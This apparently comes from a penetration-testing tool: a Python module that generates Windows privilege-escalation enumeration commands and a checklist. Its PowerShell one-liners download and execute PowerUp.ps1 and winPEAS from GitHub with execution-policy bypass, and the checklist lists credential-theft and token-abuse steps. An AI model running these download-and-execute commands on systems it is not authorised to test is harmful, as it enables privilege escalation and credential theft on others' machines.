import json
import logging
from typing import Optional

_logger = logging.getLogger(__name__)

POWERUP_CHECKS = [
    "Get-ModifiableServiceFile",
    "Get-ModifiableService",
    "Get-ServiceUnquoted",
    "Get-ModifiableRegistryAutoRun",
    "Get-UserPATH",
    "Get-ModifiableScheduledTaskFile",
    "Get-WebConfig",
]


class WindowsPEScanner:
    def __init__(self, target_ip: str = ""):
        self.target = target_ip

    def generate_powerup_cmds(self, checks: list[str] | None = None) -> list[str]:
        checks = checks or POWERUP_CHECKS
        cmds = []
        for check in checks:
            cmds.append(
                f"powershell -NoP -NonI -Exec Bypass -Command \"IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1'); Invoke-{check} | Format-Table -AutoSize\""
            )
        cmds.append(
            "powershell -NoP -NonI -Exec Bypass -Command \"IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1'); Invoke-AllChecks | Format-Table -AutoSize\""
        )
        return cmds

    def generate_winpeas_cmd(self) -> str:
        """Note: winpeas.exe needs to be pre-downloaded or accessible on target"""
        return (
            "powershell -Command \"curl -s -Uri https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe"
            " -OutFile C:\\temp\\winpeas.exe; C:\\temp\\winpeas.exe quiet\""
        )

    def generate_service_queries(self) -> list[str]:
        return [
            "sc query type= service state= all | findstr SERVICE_NAME",
            "sc query | findstr SERVICE_NAME",
            "wmic service get name,displayname,pathname,startname",
            "powershell -Command \"Get-CimInstance -ClassName Win32_Service | Select-Object Name,PathName,StartName | Format-Table -AutoSize\"",
        ]

    def generate_registry_queries(self) -> list[str]:
        return [
            "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            "reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\",
            "reg query HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
        ]

    def generate_token_queries(self) -> list[str]:
        return [
            "whoami /priv",
            "whoami /groups",
            "powershell -Command \"[System.Security.Principal.WindowsIdentity]::GetCurrent().GetTokenInformation('TokenElevationType')\"",
        ]


async def run_windows_pe_services() -> str:
    from app.services.gated_exec import deprecated_action
    scanner = WindowsPEScanner()
    results = {"services": [], "deprecated": True}
    for cmd in scanner.generate_service_queries():
        dep = deprecated_action(f"{cmd}: Windows enumeration is not expressible through the gate")
        results["services"].append({"command": cmd, "output": dep.stderr[:500]})
    return json.dumps(results, indent=2)


async def run_windows_pe_registry() -> str:
    from app.services.gated_exec import deprecated_action
    scanner = WindowsPEScanner()
    results = {"registry": [], "deprecated": True}
    for cmd in scanner.generate_registry_queries():
        dep = deprecated_action(f"{cmd}: Windows enumeration is not expressible through the gate")
        results["registry"].append({"command": cmd, "output": dep.stderr[:500]})
    return json.dumps(results, indent=2)


async def run_windows_pe_tokens() -> str:
    from app.services.gated_exec import deprecated_action
    scanner = WindowsPEScanner()
    results = {"tokens": [], "deprecated": True}
    for cmd in scanner.generate_token_queries():
        dep = deprecated_action(f"{cmd}: Windows enumeration is not expressible through the gate")
        results["tokens"].append({"command": cmd, "output": dep.stderr[:500]})
    return json.dumps(results, indent=2)


async def run_windows_privesc_checklist() -> str:
    return json.dumps({
        "title": "Windows Privilege Escalation Checklist",
        "sections": [
            {"name": "Kernel Exploits", "description": "Check OS version and patch level for known exploits", "commands": ["systeminfo", "wmic qfe list", "Get-HotFix"]},
            {"name": "Service Misconfigurations", "description": "Unquoted service paths, weak service permissions, writable binaries", "commands": ["sc query", "wmic service", "accesschk.exe"]},
            {"name": "AlwaysInstallElevated", "description": "Check registry for AlwaysInstallElevated (MSI elevation)", "commands": ["reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer", "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer"]},
            {"name": "Token Privileges", "description": "SeImpersonatePrivilege, SeAssignPrimaryTokenPrivilege (juicy-potato)", "commands": ["whoami /priv"]},
            {"name": "Registry AutoRun", "description": "Autorun entries writable by current user", "commands": ["reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"]},
            {"name": "Scheduled Tasks", "description": "Writable scheduled tasks running as SYSTEM", "commands": ["schtasks /query /fo LIST /v"]},
            {"name": "Credential Theft", "description": "Saved credentials, SAM, LSASS, unattended install files", "commands": ["cmdkey /list", "dir C:\\Unattend.xml"]},
            {"name": "PowerUp", "description": "Automated enumeration with PowerUp.ps1", "commands": ["IEX(New-Object Net.WebClient).DownloadString('...PowerUp.ps1'); Invoke-AllChecks"]},
            {"name": "winPEAS", "description": "Comprehensive Windows PE enumeration binary", "commands": ["winPEASx64.exe quiet"]},
        ]
    }, indent=2)
